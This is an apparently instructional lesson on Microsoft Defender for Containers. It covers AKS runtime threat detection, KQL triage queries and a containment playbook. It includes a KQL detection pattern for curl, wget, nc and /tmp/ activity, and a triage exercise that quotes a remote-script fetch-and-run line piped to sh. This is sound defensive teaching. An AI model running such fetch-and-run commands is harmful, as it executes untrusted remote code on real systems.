# Microsoft Defender for Containers & AKS Runtime Security

> **Level 4 · Prerequisites:** AKS, Container Security, Azure Monitor/KQL · **Estimated Time:** 28 minutes

## Learning Objectives
1. Explain how **Microsoft Defender for Containers** protects **registry, control plane, and worker-node runtime** together.
2. Distinguish **Shift-Left scanning**, **Admission Control**, and **Runtime Threat Detection** in interviews.
3. Investigate suspicious container alerts (**binary drift, crypto mining, web shells, `kubectl exec` abuse**) using **Log Analytics KQL**.
4. Design a calm **Incident Containment Playbook** (isolate pod without destroying forensic evidence!).

## 1. Architecture Components
Microsoft Defender for Containers protects the entire container lifecycle across AKS, ACR, and multi-cloud clusters (EKS/GKE via Azure Arc):

```mermaid
flowchart TB
  ACR[Azure Container Registry] --> Scan[Agentless Vulnerability Scan<br/>OS + Language Packages]
  CP[AKS Control Plane / API Server] --> Posture[Agentless Posture Management<br/>& Control-Plane Audit]
  Nodes[AKS Worker Nodes] --> Sensor[Defender Sensor DaemonSet<br/>Process, File, Network Telemetry]
  Sensor --> Alerts[MITRE ATT&CK Alerts<br/>& Defender XDR / Log Analytics]
```

## 2. Key Runtime Threat Detections on AKS
- **Binary Drift Detection:** Flags when a running container executes binaries not present in the original immutable image (classic post-exploitation drop!).
- **Crypto Mining Activity:** Detects mining signatures, stratum connections, and anomalous CPU patterns.
- **Web Shell Activity:** Identifies web-shell spawning behavior inside internet-facing web/API pods.
- **Network Reconnaissance:** Flags port scanning / lateral movement utilities inside pods.
- **Runtime Antimalware (Optional):** Enhanced `anti-malware-collector` layer alerting or blocking malicious executables.
- **Security Gating (Admission Control):** Blocks high-risk/vulnerable images before scheduling.

## 3. Enabling via Azure CLI (Guardrail: incurs Defender plan cost)
```bash
# Check plan pricing/status on subscription BEFORE enabling in production!
az security pricing show --name Containers

# Enable Defender for Containers plan on target subscription
az security pricing create --name Containers --tier standard

# Verify Defender sensor DaemonSet pods are healthy on AKS nodes
kubectl get ds -n kube-system | grep -i defender
kubectl get pods -n kube-system -l app=microsoft-defender-collector-ds -o wide
```

## 4. Runtime Triage KQL Queries (Log Analytics)
```kusto
// Investigate suspicious child processes executed inside containers
CloudProcessEvents
| where TimeGenerated > ago(24h)
| where ProcessCommandLine has_any ("curl", "wget", "nc ", "nmap", "chmod +x", "/tmp/")
| project TimeGenerated, Computer, ProcessName, ProcessCommandLine, InitiatingProcessName
| order by TimeGenerated desc
| take 50
```

```kusto
// Audit privileged pod creations or exec sessions hitting AKS API server
CloudAuditEvents
| where TimeGenerated > ago(24h)
| where Verb in ("create", "exec")
| take 50
```

## 5. Runtime Incident Containment Playbook (5 Steps)
When a **High/Critical Binary Drift** or **Reverse Shell** alert fires on a production AKS pod:
1. **Do NOT blindly delete the pod first** — deleting destroys live memory/filesystem evidence!
2. **Quarantine network traffic immediately** by applying a deny-all `NetworkPolicy` matching the compromised pod's unique label (or swap its label off the `Service` selector).
3. **Preserve evidence:** Snapshot pod logs, `kubectl describe pod`, image digest (`imageID`), and check who ran `kubectl exec` or which Ingress route hit the container.
4. **Rotate exposed credentials:** Revoke/rotate any secret or token reachable via that pod's `ServiceAccount` / `SecretProviderClass` / DB connection.
5. **Remediate permanently:** Patch the base image/app CVE, enforce `readOnlyRootFilesystem: true` + `drop: ["ALL"]` + `Kyverno` signed-image policy, and redeploy cleanly from GitOps.

## 6. Admission Control vs Runtime Detection (Interview Distinction)
| Layer | Tool Example | What It Prevents / Detects |
| :--- | :--- | :--- |
| **Shift-left (Build)** | Trivy, SonarQube, Fortify, Black Duck, Checkov | Stops known CVEs, secrets & misconfigs before pushing |
| **Gate (Admission)** | Kyverno / OPA Gatekeeper / Defender Security Gating | Blocks unsigned or privileged pods from starting |
| **Runtime (Detect & Respond)** | Defender for Containers Sensor | Catches zero-days, binary drift, `kubectl exec` abuse & active compromise |

## 7. Common Mistakes & Troubleshooting Matrix

| Mistake / Symptom | Impact | Fix |
| :--- | :--- | :--- |
| Assuming Trivy in CI replaces runtime security | Zero-days and compromised deps run completely blind in Prod | Combine Shift-Left + Admission + Runtime Sensor (**defense in depth**). |
| Debugging pods via `ssh`/`curl` installed inside running prod containers | Triggers false-positive binary drift alerts & widens attack surface | Use minimal/distroless images + **`kubectl debug` ephemeral containers** with strict RBAC. |
| Enabling Defender blindly in all sandbox subscriptions | Unexpected per-vCore monthly billing | Review Defender pricing tier and scope explicitly via Terraform / Azure Policy. |
| Treating `exec` into prod as routine | Hard to separate admins from attackers during breach triage | Gate `pods/exec` behind JIT/PIM approvals and alert on unexpected exec sessions. |

## 8. Practical Self-Check Exercises
1. **Alert Triage Drill:** Defender flags `curl http://unknown-host/x.sh | sh` inside your `claims-api` pod. List your exact **first 3 containment actions** in order (quarantine vs delete!).
2. **Defense-in-Depth Pitch:** Explain in 30 seconds why you run **Trivy**, **Kyverno**, and **Defender for Containers** together rather than picking just one.
3. **KQL Filter Check:** Modify the `CloudProcessEvents` query above conceptually to exclude known read-only health checks and surface only executions originating under `/tmp/` or `/dev/shm/`.
4. **Hardening Preventative Control:** Which two Kubernetes `securityContext` fields directly neutralize attackers trying to write dropped binaries onto a container root filesystem?

## 9. Official References
- Microsoft Defender for Containers Overview: https://learn.microsoft.com/en-us/azure/defender-for-cloud/defender-for-containers-introduction
- Container Security Architecture: https://learn.microsoft.com/en-us/azure/defender-for-cloud/containers-architecture
- Runtime Alerts Reference: https://learn.microsoft.com/en-us/azure/defender-for-cloud/alerts-reference
- Azure Monitor KQL Reference: https://learn.microsoft.com/en-us/azure/azure-monitor/logs/get-started-queries
